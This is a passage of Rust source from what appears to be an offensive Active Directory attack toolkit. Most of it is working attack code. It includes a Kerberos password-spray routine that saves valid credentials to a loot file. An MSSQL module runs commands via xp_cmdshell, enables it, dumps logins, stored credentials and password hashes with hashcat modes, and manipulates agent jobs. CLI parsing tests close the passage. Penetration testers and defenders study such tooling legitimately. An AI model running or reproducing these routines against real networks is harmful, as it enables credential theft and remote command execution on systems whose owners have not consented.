                    tokio::time::sleep(std::time::Duration::from_millis(delay.max(50))).await;
                }

                if !valid_creds.is_empty() {
                    println!(
                        "\n{} {} valid credentials found!",
                        "[+]".green(),
                        valid_creds.len()
                    );
                    // Write to file
                    let out_path = match crate::loot::save_text(
                        "spray_valid_creds",
                        &(valid_creds.join("\n") + "\n"),
                    ) {
                        Ok(p) => p,
                        Err(_) => std::path::PathBuf::from("./loot/spray_valid_creds.txt"),
                    };
                    println!("  Written to {}", out_path.display());
                } else {
                    println!("\n{} No valid credentials found", "[-]".red());
                }
                return 0;
            }
            Err(e) => {
                banner::print_fail(&format!("Cannot read user-pass-list {}: {}", upl_path, e));
                return 1;
            }
        }
    }

    // Build username list: local -U flag > global --user-list > LDAP > embedded fallback
    let users: Vec<String> = if let Some(path) = userlist {
        match std::fs::read_to_string(path) {
            Ok(content) => content
                .lines()
                .map(|l| l.trim().to_string())
                .filter(|l| !l.is_empty())
                .collect(),
            Err(e) => {
                banner::print_fail(&format!("Cannot read userlist {}: {}", path, e));
                return 1;
            }
        }
    } else if use_ldap {
        // Try authenticated LDAP enumeration; fallback to embedded on failure
        let ldap_user = cli.username.as_deref().unwrap_or("");
        let ldap_pass = cli.password.as_deref().unwrap_or("");
        match overthrone_core::proto::ldap::LdapSession::connect(
            &dc, &domain, ldap_user, ldap_pass, false,
        )
        .await
        {
            Ok(mut conn) => match conn.enumerate_users().await {
                Ok(ad_users) => ad_users.into_iter().map(|u| u.sam_account_name).collect(),
                Err(e) => {
                    banner::print_warn(&format!(
                        "LDAP enumerate failed, using embedded list: {}",
                        e
                    ));
                    overthrone_hunter::userenum::embedded_usernames()
                }
            },
            Err(e) => {
                banner::print_warn(&format!("LDAP connect failed, using embedded list: {}", e));
                overthrone_hunter::userenum::embedded_usernames()
            }
        }
    } else {
        overthrone_hunter::userenum::embedded_usernames()
    };

    println!(
        "{} Spraying {} users against {} with password '{}'",
        "".bright_black(),
        users.len(),
        domain.cyan(),
        password.yellow()
    );
    println!(
        "{} Delay: {}ms Jitter: {}ms",
        "⏱".bright_black(),
        delay,
        jitter
    );

    let mut valid_creds = Vec::new();
    let mut locked_out = 0u32;
    use futures::stream::FuturesUnordered;
    use overthrone_core::proto::kerberos;
    use std::pin::Pin;
    use std::time::Duration;

    let concurrency = _concurrency.max(1);
    let delay_ms = delay.max(200);

    let make_task = |user: String| {
        let dc = dc.clone();
        let domain = domain.clone();
        let password = password.to_string();
        Box::pin(async move {
            let res = kerberos::request_tgt(&dc, &domain, &user, &password, false).await;
            (user, res)
        })
            as Pin<
                Box<
                    dyn futures::Future<
                            Output = (
                                String,
                                Result<
                                    overthrone_core::proto::kerberos::TicketGrantingData,
                                    overthrone_core::error::OverthroneError,
                                >,
                            ),
                        > + Send,
                >,
            >
    };

    let mut pending = FuturesUnordered::new();
    let mut users_iter = users.into_iter();

    // Prime: start up to `concurrency` tasks with delay between each
    for _ in 0..concurrency {
        if let Some(user) = users_iter.next() {
            pending.push(make_task(user));
            tokio::time::sleep(Duration::from_millis(delay_ms)).await;
        }
    }

    let total_users = users_iter.len() + concurrency;
    while let Some((user, res)) = pending.next().await {
        match res {
            Ok(_tgt) => {
                println!(
                    " {} {}:{} -- {}",
                    "[+]".green(),
                    user.bold(),
                    password,
                    "VALID".green().bold()
                );
                valid_creds.push(user.clone());
            }
            Err(e) => {
                let err_str = format!("{}", e);
                if err_str.contains("KDC_ERR_CLIENT_REVOKED") || err_str.contains("LOCKED") {
                    println!(
                        " {} {} -- {}",
                        "[!]".yellow(),
                        user,
                        "LOCKED OUT".red().bold()
                    );
                    locked_out += 1;
                    if locked_out >= 3 {
                        banner::print_fail(
                            "3+ lockouts detected -- aborting spray to avoid mass lockout",
                        );
                        return 1;
                    }
                } else {
                    let prefix = if err_str.contains("PREAUTH_FAILED")
                        || err_str.contains("C_PRINCIPAL_UNKNOWN")
                    {
                        "[-]"
                    } else {
                        "?"
                    };
                    println!(" {} {} -- {}", prefix.dimmed(), user, err_str);
                }
            }
        }

        tokio::time::sleep(Duration::from_millis(delay_ms)).await;
        if let Some(next_user) = users_iter.next() {
            pending.push(make_task(next_user));
        }
    }

    // Write valid creds to file
    if !valid_creds.is_empty() {
        let content: String = valid_creds
            .iter()
            .map(|user| format!("{}\\{}:{}", domain, user, password))
            .collect::<Vec<_>>()
            .join("\n")
            + "\n";
        let creds_file = match crate::loot::save_text("spray_valid_creds", &content) {
            Ok(p) => p,
            Err(_) => std::path::PathBuf::from("./loot/spray_valid_creds.txt"),
        };
        banner::print_success(&format!(
            "{}/{} valid creds found! Written to {}",
            valid_creds.len(),
            total_users,
            creds_file.display()
        ));
    } else {
        println!(
            "\n{} 0/{} valid credentials found",
            "->".dimmed(),
            total_users
        );
    }
    0
}

// `autopwn` command removed; `autopwn.rs` remains as reference but autopwn execution
// is intentionally disabled. Wizard remains the interactive/autonomous interface.

// cmd_mssql
async fn cmd_mssql(cli: &Cli, action: MssqlAction, proxy: Option<&str>) -> i32 {
    use overthrone_core::mssql::{MssqlClient, MssqlConfig, mssql_hash_kind, mssql_hashcat_mode};

    banner::print_module_banner("MSSQL");
    let creds = match require_creds(cli) {
        Ok(c) => c,
        Err(e) => return e,
    };

    // Determine auth type: password, NT hash, or reject ticket
    let use_hash = match &creds.auth {
        auth::AuthData::KerberosTicket(_) => {
            banner::print_fail(
                "MSSQL TDS authentication does not support Kerberos tickets; \
 use --username/--password or --nt-hash instead",
            );
            return 1;
        }
        auth::AuthData::NtlmHash(_) => true,
        auth::AuthData::Password(_) => false,
    };
    let (secret, _) = creds.secret_and_hash_flag().unwrap_or_default();

    if let Some(p) = proxy {
        banner::print_info(&format!("Using SOCKS5 proxy: {}", p));
    }

    match action {
        MssqlAction::Query {
            target,
            query,
            database,
        } => {
            println!(
                "{} Querying {} -- database: {} -- sql: {}",
                "".bright_black(),
                target.cyan(),
                database.cyan(),
                query.yellow()
            );
            let config = if use_hash {
                MssqlConfig::new(&target)
                    .with_ntlm_hash_auth(&creds.domain, &creds.username, &secret)
                    .with_database(&database)
                    .with_proxy(proxy)
            } else {
                MssqlConfig::new(&target)
                    .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                    .with_database(&database)
                    .with_proxy(proxy)
            };
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect to {} failed: {}", target, e));
                    return 1;
                }
            };
            match client.query(&query).await {
                Ok(result) => {
                    if result.columns.is_empty() {
                        banner::print_info("Query returned no columns");
                    } else {
                        let header = result.columns.join(" | ");
                        println!("{}", header.bold());
                        println!("{}", "-".repeat(header.len()));
                        for row in &result.rows {
                            let vals: Vec<&str> =
                                row.iter().map(|v| v.as_deref().unwrap_or("NULL")).collect();
                            println!("{}", vals.join(" | "));
                        }
                        banner::print_success(&format!("{} row(s) returned", result.rows.len()));
                    }
                }
                Err(e) => {
                    banner::print_fail(&format!("Query failed: {}", e));
                    let _ = client.close().await;
                    return 1;
                }
            }
            let _ = client.close().await;
        }
        MssqlAction::XpCmdShell { target, command } => {
            println!(
                "{} Executing xp_cmdshell on {} -- command: {}",
                "!".bright_black(),
                target.cyan(),
                command.yellow()
            );
            let config = MssqlConfig::new(&target)
                .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                .with_database("master")
                .with_proxy(proxy);
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect to {} failed: {}", target, e));
                    return 1;
                }
            };
            match client.execute_xp_cmdshell(&command).await {
                Ok(output) => {
                    if output.is_empty() {
                        banner::print_info("Command produced no output");
                    } else {
                        println!("{}", output);
                    }
                    banner::print_success("xp_cmdshell executed");
                }
                Err(e) => {
                    banner::print_fail(&format!("xp_cmdshell failed: {}", e));
                    let _ = client.close().await;
                    return 1;
                }
            }
            let _ = client.close().await;
        }
        MssqlAction::LinkedServers { target } => {
            println!(
                "{} Enumerating linked servers on {}",
                "".bright_black(),
                target.cyan()
            );
            let config = MssqlConfig::new(&target)
                .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                .with_database("master")
                .with_proxy(proxy);
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect to {} failed: {}", target, e));
                    return 1;
                }
            };
            match client.enumerate_linked_servers().await {
                Ok(servers) => {
                    if servers.is_empty() {
                        banner::print_info("No linked servers found");
                    } else {
                        for srv in &servers {
                            print!(
                                " {} {} | source: {} | provider: {}",
                                "->".cyan(),
                                srv.name.bold(),
                                srv.data_source.yellow(),
                                srv.provider.bright_black()
                            );
                            if srv.rpc_out_enabled {
                                print!(" [RPC-out]");
                            }
                            if srv.data_access_enabled {
                                print!(" [data-access]");
                            }
                            println!();
                        }
                        banner::print_success(&format!("{} linked server(s) found", servers.len()));
                    }
                }
                Err(e) => {
                    banner::print_fail(&format!("Linked server enumeration failed: {}", e));
                    let _ = client.close().await;
                    return 1;
                }
            }
            let _ = client.close().await;
        }
        MssqlAction::EnableXpCmdShell { target } => {
            println!(
                "{} Enabling xp_cmdshell on {}",
                "".bright_black(),
                target.cyan()
            );
            let config = MssqlConfig::new(&target)
                .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                .with_database("master")
                .with_proxy(proxy);
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect to {} failed: {}", target, e));
                    return 1;
                }
            };
            match client.enable_xp_cmdshell().await {
                Ok(()) => {
                    banner::print_success("xp_cmdshell enabled successfully");
                }
                Err(e) => {
                    banner::print_fail(&format!("Failed to enable xp_cmdshell: {}", e));
                    let _ = client.close().await;
                    return 1;
                }
            }
            let _ = client.close().await;
        }
        MssqlAction::CheckXpCmdShell { target } => {
            println!(
                "{} Checking xp_cmdshell status on {}",
                "".bright_black(),
                target.cyan()
            );
            let config = MssqlConfig::new(&target)
                .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                .with_database("master")
                .with_proxy(proxy);
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect to {} failed: {}", target, e));
                    return 1;
                }
            };
            match client.check_xp_cmdshell().await {
                Ok(enabled) => {
                    if enabled {
                        banner::print_success("xp_cmdshell is ENABLED");
                    } else {
                        banner::print_info("xp_cmdshell is DISABLED");
                    }
                }
                Err(e) => {
                    banner::print_fail(&format!("Status check failed: {}", e));
                    let _ = client.close().await;
                    return 1;
                }
            }
            let _ = client.close().await;
        }
        MssqlAction::Audit {
            targets,
            crawl_links,
            output,
        } => {
            println!("{} Running MSSQL security audit...", ">".bright_black());
            println!(" Target(s): {}", targets.join(", "));
            if crawl_links {
                println!(" Linked server crawling: enabled");
            }

            use overthrone_reaper::mssql_audit::build_mssql_audit_checks;
            let checks = build_mssql_audit_checks();
            println!(" {} checks configured", checks.len());

            let mut all_findings: Vec<serde_json::Value> = Vec::new();

            for target in &targets {
                println!("{} Auditing {}...", ">".bright_black(), target.cyan());

                let config = MssqlConfig::new(target.as_str())
                    .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                    .with_database("master")
                    .with_proxy(proxy);
                let mut client = match MssqlClient::connect(config).await {
                    Ok(c) => c,
                    Err(e) => {
                        banner::print_fail(&format!("Connect to {} failed: {}", target, e));
                        continue;
                    }
                };

                let mut server_findings: Vec<serde_json::Value> = Vec::new();
                for check in &checks {
                    match client.query(&check.query).await {
                        Ok(results) => {
                            let vulnerable = !results.rows.is_empty();
                            if vulnerable {
                                let finding = serde_json::json!({
                                "server": target,
                                "check": check.name,
                                "category": format!("{:?}", check.category),
                                "description": check.description,
                                "finding": check.finding,
                                "remediation": check.remediation,
                                "severity": format!("{:?}", check.severity),
                                });
                                println!(
                                    " {} [{}] {}",
                                    match check.severity {
                                        overthrone_reaper::mssql_audit::Severity::Critical =>
                                            "".to_string(),
                                        overthrone_reaper::mssql_audit::Severity::High =>
                                            "".to_string(),
                                        overthrone_reaper::mssql_audit::Severity::Medium =>
                                            "".to_string(),
                                        _ => "".to_string(),
                                    },
                                    check.name,
                                    check.description.bright_black()
                                );
                                server_findings.push(finding);
                            }
                        }
                        Err(e) => {
                            println!(" {} {} check error: {}", "!".yellow(), check.name, e);
                        }
                    }
                }

                let _ = client.close().await;

                banner::print_success(&format!(
                    "{}: {} vulnerability(ies) found",
                    target,
                    server_findings.len()
                ));
                all_findings.extend(server_findings);
            }

            if let Some(out_path) = output {
                let json = serde_json::to_string_pretty(&serde_json::json!({
                "targets": &targets,
                "crawl_links": crawl_links,
                "total_checks": checks.len(),
                "findings_count": all_findings.len(),
                "findings": &all_findings,
                }))
                .unwrap_or_default();
                let path = out_path.clone();
                match tokio::fs::write(&path, json.as_bytes()).await {
                    Ok(_) => banner::print_success(&format!("Audit written to {}", out_path)),
                    Err(e) => banner::print_fail(&format!("Failed to write audit: {}", e)),
                }
            }
        }
        MssqlAction::DumpCredentials { target, database } => {
            let config = MssqlConfig::new(&target)
                .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                .with_database(database.as_str())
                .with_proxy(proxy);
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect failed: {}", e));
                    return 1;
                }
            };

            banner::print_info("SQL Server Logins:");
            if let Ok(result) = client.query(
 "SELECT name, principal_id, type_desc, is_disabled, is_policy_checked, is_expiration_checked FROM sys.sql_logins ORDER BY name"
 ).await {
 for row in &result.rows {
 let name = row.first().and_then(|v| v.as_deref()).unwrap_or("?");
 let disabled = row.get(3).and_then(|v| v.as_deref()).unwrap_or("?");
 println!(" {} | disabled:{}", name.cyan(), disabled.yellow());
 }
 if !result.rows.is_empty() {
 banner::print_success(&format!("{} SQL login(s) found", result.rows.len()));
 }
 }

            banner::print_info("Stored Credentials:");
            if let Ok(result) = client
                .query("SELECT name, credential_identity FROM sys.credentials ORDER BY name")
                .await
            {
                for row in &result.rows {
                    let name = row.first().and_then(|v| v.as_deref()).unwrap_or("?");
                    let ident = row.get(1).and_then(|v| v.as_deref()).unwrap_or("?");
                    println!(" {} -> identity: {}", name.cyan(), ident.yellow());
                }
            }

            banner::print_info("Linked Server Mappings:");
            if let Ok(result) = client.query(
 "SELECT s.name, l.remote_name, l.uses_self_credential FROM sys.servers s JOIN sys.linked_logins l ON s.server_id = l.server_id WHERE s.is_linked = 1"
 ).await {
 for row in &result.rows {
 let srv = row.first().and_then(|v| v.as_deref()).unwrap_or("?");
 let remote = row.get(1).and_then(|v| v.as_deref()).unwrap_or("?");
 let self_cred = row.get(2).and_then(|v| v.as_deref()).unwrap_or("0");
 println!(" {} -> remote: {} [self_credential: {}]", srv.cyan(), remote.yellow(), self_cred);
 }
 }

            banner::print_info("Empty Password Check:");
            if let Ok(result) = client
                .query("SELECT name FROM sys.sql_logins WHERE PWDCOMPARE('', password_hash) = 1")
                .await
            {
                for row in &result.rows {
                    let name = row.first().and_then(|v| v.as_deref()).unwrap_or("?");
                    println!(" {} -- EMPTY PASSWORD", name.red().bold());
                }
                if result.rows.is_empty() {
                    banner::print_info("No empty-password logins");
                }
            }

            let _ = client.close().await;
        }
        MssqlAction::Search {
            target,
            keyword,
            regex,
            database,
            max_rows,
        } => {
            if keyword.is_none() && regex.is_none() {
                banner::print_fail("Specify --keyword or --regex for content search");
                return 1;
            }

            let config = MssqlConfig::new(&target)
                .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                .with_database(database.as_deref().unwrap_or("master"))
                .with_proxy(proxy);
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect failed: {}", e));
                    return 1;
                }
            };

            let dbs: Vec<String> = match database {
 Some(ref db) => vec![db.clone()],
 None => match client.query(
 "SELECT name FROM sys.databases WHERE database_id > 4 AND state = 0 ORDER BY name"
 ).await {
 Ok(r) => r.rows.iter().filter_map(|row| row.first().and_then(|v| v.clone())).collect(),
 Err(e) => { banner::print_fail(&format!("Failed: {}", e)); let _ = client.close().await; return 1; }
 }
 };

            if dbs.is_empty() {
                banner::print_info("No user databases");
                let _ = client.close().await;
                return 0;
            }

            let mut total = 0usize;
            for db in &dbs {
                let _ = client.query(&format!("USE [{}]", db)).await;
                let tables = match client.query(
 "SELECT TABLE_SCHEMA, TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE = 'BASE TABLE' AND TABLE_SCHEMA != 'sys'"
 ).await {
 Ok(r) => r.rows,
 Err(_) => continue,
 };

                for t in &tables {
                    let schema = t.first().and_then(|v| v.as_deref()).unwrap_or("dbo");
                    let table = t.get(1).and_then(|v| v.as_deref()).unwrap_or("?");
                    let full = format!("{}.{}", schema, table);

                    let cols = match client.query(&format!(
 "SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_SCHEMA='{}' \
 AND TABLE_NAME='{}' AND DATA_TYPE IN ('varchar','nvarchar','text','ntext','char','nchar')",
 schema.replace('\'', "''"), table.replace('\'', "''")
 )).await {
 Ok(r) => r.rows,
 Err(_) => continue,
 };

                    let col_names: Vec<String> = cols
                        .iter()
                        .filter_map(|r| r.first().and_then(|v| v.clone()))
                        .collect();
                    if col_names.is_empty() {
                        continue;
                    }

                    let term = match (&keyword, &regex) {
                        (Some(kw), _) => col_names
                            .iter()
                            .map(|c| format!("{} LIKE '%{}%'", c, kw.replace('\'', "''")))
                            .collect::<Vec<_>>()
                            .join(" OR "),
                        (_, Some(rx)) => col_names
                            .iter()
                            .map(|c| format!("{} LIKE '%{}%'", c, rx.replace('\'', "''")))
                            .collect::<Vec<_>>()
                            .join(" OR "),
                        _ => {
                            banner::print_fail("No --keyword or --regex provided for search");
                            return 1;
                        }
                    };

                    match client
                        .query(&format!(
                            "SELECT TOP {} {} FROM {} WHERE {}",
                            max_rows,
                            col_names.join(", "),
                            full,
                            term
                        ))
                        .await
                    {
                        Ok(sr) if !sr.rows.is_empty() => {
                            total += sr.rows.len();
                            println!(" {} ({} hits)", full.cyan(), sr.rows.len());
                            for row in &sr.rows {
                                println!(
                                    " {}",
                                    row.iter()
                                        .map(|v| v.as_deref().unwrap_or("NULL"))
                                        .collect::<Vec<_>>()
                                        .join(" | ")
                                        .bright_black()
                                );
                            }
                        }
                        _ => {}
                    }
                }
            }
            if total == 0 {
                banner::print_info("No matches");
            } else {
                banner::print_success(&format!("{} match(es)", total));
            }
            let _ = client.close().await;
        }
        MssqlAction::GetSid { target } => {
            let config = if use_hash {
                MssqlConfig::new(&target)
                    .with_ntlm_hash_auth(&creds.domain, &creds.username, &secret)
                    .with_database("master")
                    .with_proxy(proxy)
            } else {
                MssqlConfig::new(&target)
                    .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                    .with_database("master")
                    .with_proxy(proxy)
            };
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect failed: {}", e));
                    return 1;
                }
            };
            match client.get_domain_sid().await {
                Ok(sid) => banner::print_success(&format!("Domain SID {}", sid)),
                Err(e) => {
                    banner::print_fail(&format!("Failed to query domain SID: {}", e));
                    let _ = client.close().await;
                    return 1;
                }
            }
            let _ = client.close().await;
        }
        MssqlAction::ListBackups { target } => {
            let config = if use_hash {
                MssqlConfig::new(&target)
                    .with_ntlm_hash_auth(&creds.domain, &creds.username, &secret)
                    .with_database("master")
                    .with_proxy(proxy)
            } else {
                MssqlConfig::new(&target)
                    .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                    .with_database("master")
                    .with_proxy(proxy)
            };
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect failed: {}", e));
                    return 1;
                }
            };
            match client.list_backups().await {
                Ok(result) if result.rows.is_empty() => banner::print_info("No backups returned"),
                Ok(result) => {
                    let header = format!(
                        "{:<20} {:<15} {}",
                        "Backup Name", "Encryption", "Backup Path"
                    );
                    println!("{}", header.bold());
                    println!("{}", "-".repeat(header.len()));
                    for row in &result.rows {
                        let name = row.first().and_then(|v| v.as_deref()).unwrap_or("-").trim();
                        let encrypted = row.get(3).and_then(|v| v.as_deref()).unwrap_or("-").trim();
                        let path = row.get(2).and_then(|v| v.as_deref()).unwrap_or("-").trim();
                        println!("{:<20} {:<15} {}", name.cyan(), encrypted.yellow(), path);
                    }
                    banner::print_success(&format!("{} backup(s) found", result.rows.len()));
                }
                Err(e) => {
                    banner::print_fail(&format!("Backup enumeration failed: {}", e));
                    let _ = client.close().await;
                    return 1;
                }
            }
            let _ = client.close().await;
        }
        MssqlAction::LocalHashes { target } => {
            let config = if use_hash {
                MssqlConfig::new(&target)
                    .with_ntlm_hash_auth(&creds.domain, &creds.username, &secret)
                    .with_database("master")
                    .with_proxy(proxy)
            } else {
                MssqlConfig::new(&target)
                    .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                    .with_database("master")
                    .with_proxy(proxy)
            };
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect failed: {}", e));
                    return 1;
                }
            };
            match client.list_local_logins().await {
                Ok(result) if result.rows.is_empty() => {
                    banner::print_info("No SQL logins returned")
                }
                Ok(result) => {
                    let header = format!("{:<16} {:<10} {}", "Login Name", "Hash type", "Hash");
                    println!("{}", header.bold());
                    println!("{}", "-".repeat(header.len()));
                    for row in &result.rows {
                        let name = row.first().and_then(|v| v.as_deref()).unwrap_or("-");
                        let hash = row.get(2).and_then(|v| v.as_deref()).unwrap_or("");
                        if hash.eq_ignore_ascii_case("NULL") || hash.is_empty() {
                            continue;
                        }
                        let kind = row
                            .get(1)
                            .and_then(|v| v.as_deref())
                            .map(str::to_string)
                            .unwrap_or_else(|| mssql_hash_kind(hash).to_string());
                        let mode = mssql_hashcat_mode(hash)
                            .map(|m| format!("  (hashcat -m {})", m))
                            .unwrap_or_default();
                        println!("{:<16} {:<10} {}{}", name.cyan(), kind.yellow(), hash, mode);
                    }
                    banner::print_success(&format!("{} SQL login(s) found", result.rows.len()));
                }
                Err(e) => {
                    banner::print_fail(&format!("Local hash dump failed: {}", e));
                    let _ = client.close().await;
                    return 1;
                }
            }
            let _ = client.close().await;
        }
        MssqlAction::AgentJob {
            target,
            action,
            name,
        } => {
            println!(
                "{} Managing jobs on {} -- action: {}",
                ">".bright_black(),
                target.cyan(),
                action.yellow()
            );
            let config = MssqlConfig::new(&target)
                .with_ntlm_auth(&creds.domain, &creds.username, &secret)
                .with_database("msdb")
                .with_proxy(proxy);
            let mut client = match MssqlClient::connect(config).await {
                Ok(c) => c,
                Err(e) => {
                    banner::print_fail(&format!("Connect failed: {}", e));
                    return 1;
                }
            };

            match action.as_str() {
 "list" => match client.query(
 "SELECT j.name, j.enabled, j.description, SUSER_SNAME(j.owner_sid) AS owner, \
 COUNT(js.step_id) AS steps FROM msdb.dbo.sysjobs j \
 LEFT JOIN msdb.dbo.sysjobsteps js ON j.job_id = js.job_id \
 GROUP BY j.name, j.enabled, j.description, j.owner_sid ORDER BY j.name"
 ).await {
 Ok(r) if !r.rows.is_empty() => {
 for row in &r.rows {
 println!(" {} | owner: {} | steps: {} | {}",
 row.first().and_then(|v| v.as_deref()).unwrap_or("?").cyan(),
 row.get(3).and_then(|v| v.as_deref()).unwrap_or("?").yellow(),
 row.get(4).and_then(|v| v.as_deref()).unwrap_or("0"),
 if row.get(1).and_then(|v| v.as_deref()) == Some("1") { "ENABLED".green() } else { "DISABLED".bright_black() }
 );
 }
 }
 Ok(_) => banner::print_info("No jobs found"),
 Err(e) => banner::print_fail(&format!("List failed: {}", e)),
 },
 act @ ("start" | "stop" | "delete") => {
 let job_name = match name.as_deref() {
 Some(n) => n,
 None => { banner::print_fail("--name required"); let _ = client.close().await; return 1; }
 };
 let sp = match act {
 "start" => "sp_start_job",
 "stop" => "sp_stop_job",
 _ => "sp_delete_job",
 };
 match client.execute(&format!("EXEC msdb.dbo.{} @job_name = N'{}'", sp, job_name.replace('\'', "''"))).await {
 Ok(_) => banner::print_success(&format!("Job '{}' {}", job_name, act)),
 Err(e) => banner::print_fail(&format!("Failed to {} '{}': {}", act, job_name, e)),
 }
 }
 other => banner::print_fail(&format!("Unknown action '{}'. Use: list, start, stop, delete", other)),
 }
            let _ = client.close().await;
        }
    }
    0
}

/// Returns a list of compiled-in feature modules.
#[allow(clippy::vec_init_then_push)]
pub fn compiled_modules() -> Vec<&'static str> {
    let mut modules = Vec::new();
    #[cfg(feature = "hunter")]
    modules.push("hunter");
    #[cfg(feature = "forge")]
    modules.push("forge");
    #[cfg(feature = "relay")]
    modules.push("relay");
    #[cfg(feature = "pilot")]
    modules.push("pilot");
    #[cfg(feature = "reaper")]
    modules.push("reaper");
    #[cfg(feature = "crawler")]
    modules.push("crawler");
    #[cfg(feature = "viewer")]
    modules.push("viewer");
    #[cfg(feature = "scribe")]
    modules.push("scribe");
    modules
}

#[cfg(test)]
mod cli_parse_tests {
    use super::*;
    use std::collections::HashMap;
    use std::time::{SystemTime, UNIX_EPOCH};

    /// Parse arguments on a thread with a larger stack.
    ///
    /// clap's derive expansion for the ~50-variant `Commands` enum is deeply
    /// recursive, and the 2 MiB stack the test harness gives spawned threads on
    /// Windows is not enough for it -- the parse overflows before any assertion
    /// runs. The real binary parses on the main thread, which has a larger stack.
    fn parse_cli(args: &[&str]) -> Cli {
        let owned: Vec<String> = args.iter().map(|s| (*s).to_string()).collect();
        std::thread::Builder::new()
            .stack_size(16 * 1024 * 1024)
            .spawn(move || {
                let refs: Vec<&str> = owned.iter().map(String::as_str).collect();
                Cli::try_parse_from(refs)
            })
            .expect("spawn parser thread")
            .join()
            .expect("parser thread panicked")
            .unwrap_or_else(|e| panic!("clap parse failed: {e}"))
    }

    /// A bare name is the share, not a path inside `C$`: `--path SYSVOL` is the
    /// root of the `SYSVOL` share.
    #[test]
    fn split_share_path_treats_a_bare_name_as_the_share() {
        assert_eq!(split_share_path("SYSVOL"), Some(("SYSVOL", "")));
        assert_eq!(split_share_path("C$"), Some(("C$", "")));
        assert_eq!(split_share_path("  NETLOGON  "), Some(("NETLOGON", "")));
        assert_eq!(split_share_path("SYSVOL/"), Some(("SYSVOL", "")));
    }

    #[test]
    fn split_share_path_splits_the_share_from_the_path() {
        assert_eq!(
            split_share_path("C$/Windows/Temp/file.txt"),
            Some(("C$", "Windows/Temp/file.txt"))
        );
        assert_eq!(
            split_share_path("SYSVOL/LAINOSCP.local/Policies"),
            Some(("SYSVOL", "LAINOSCP.local/Policies"))
        );
    }

    /// Leading and doubled separators -- the form the old `put` help told users
    /// was wrong -- must not produce an empty share name.
    #[test]
    fn split_share_path_ignores_leading_and_doubled_separators() {
        assert_eq!(
            split_share_path("//SYSVOL/scripts"),
            Some(("SYSVOL", "scripts"))
        );
        assert_eq!(
            split_share_path(r"\\SYSVOL\\scripts"),
            Some(("SYSVOL", "scripts"))
        );
    }

    #[test]
    fn split_share_path_rejects_a_path_with_no_share_name() {
        assert_eq!(split_share_path(""), None);
        assert_eq!(split_share_path("   "), None);
        assert_eq!(split_share_path("/"), None);
        assert_eq!(split_share_path("//"), None);
    }

    #[test]
    fn report_output_flag_keeps_string_type_and_public_name() {
        let cli = parse_cli(&[
            "ovt",
            "report",
            "--input",
            "engagement.json",
            "--output",
            "owner-report.md",
            "--format",
            "markdown",
        ]);

        match *cli.command {
            Commands::Report {
                ref input,
                ref output,
                format: ReportFormat::Markdown,
            } => {
                assert_eq!(input, "engagement.json");
                assert_eq!(output, "owner-report.md");
            }
            _ => panic!("expected parsed report command"),
        }
    }

    #[test]
    fn kerberos_user_enum_output_flag_keeps_optional_type_and_public_name() {
        let cli = parse_cli(&[
            "ovt",
            "kerberos",
            "user-enum",
            "-H",
            "127.0.0.1",
            "-d",
            "example.local",
            "-U",
            "users.txt",
            "-o",
            "valid-users.txt",
            "--delay",
            "10",
        ]);

        match *cli.command {
            Commands::Kerberos {
                action:
                    KerberosAction::UserEnum {
                        ref userlist,
                        ref output,
                        delay,
                        concurrency,
                        use_ldap,
                        resume,
                        ref checkpoint,
                    },
            } => {
                assert_eq!(userlist.as_deref(), Some("users.txt"));
                assert_eq!(output.as_deref(), Some("valid-users.txt"));
                assert_eq!(delay, 10);
                assert_eq!(concurrency, 10);
                assert!(!use_ldap);
                assert!(!resume);
                assert!(checkpoint.is_none());
            }
            _other => panic!("expected Kerberos::UserEnum, got different variant"),
        }
    }

    #[test]
    fn persist_enumeration_results_writes_dedicated_powerview_artifact() {
        let loot_root = std::env::temp_dir().join(format!(
            "ovt-enum-test-{}",
            SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .expect("system clock should be after UNIX epoch")
                .as_nanos()
        ));

        let result = overthrone_reaper::runner::ReaperResult {
            domain: "example.local".to_string(),
            base_dn: "DC=example,DC=local".to_string(),
            functional_level: Some(7),
            users: Vec::new(),
            groups: Vec::new(),
            computers: Vec::new(),
            ous: Vec::new(),
            gpos: Vec::new(),
            trusts: Vec::new(),
            policy: None,
            spn_accounts: Vec::new(),
            delegations: Vec::new(),
            acl_findings: Vec::new(),
            laps_entries: Vec::new(),
            gmsa_entries: Vec::new(),
            mssql_instances: Vec::new(),
            snaffle_findings: Vec::new(),
            powerview_results: Some(overthrone_reaper::powerview::PowerViewResult {
                gpo_details: vec![overthrone_reaper::powerview::GpoDetailedInfo {
 display_name: "Default Domain Policy".to_string(),
 gpo_guid: "{11111111-1111-1111-1111-111111111111}".to_string(),
 path: "\\\\example.local\\SysVol\\Policies\\{11111111-1111-1111-1111-111111111111}".to_string(),
 status: "Enabled".to_string(),
 linked_to: vec!["DC=example,DC=local".to_string()],
 }],
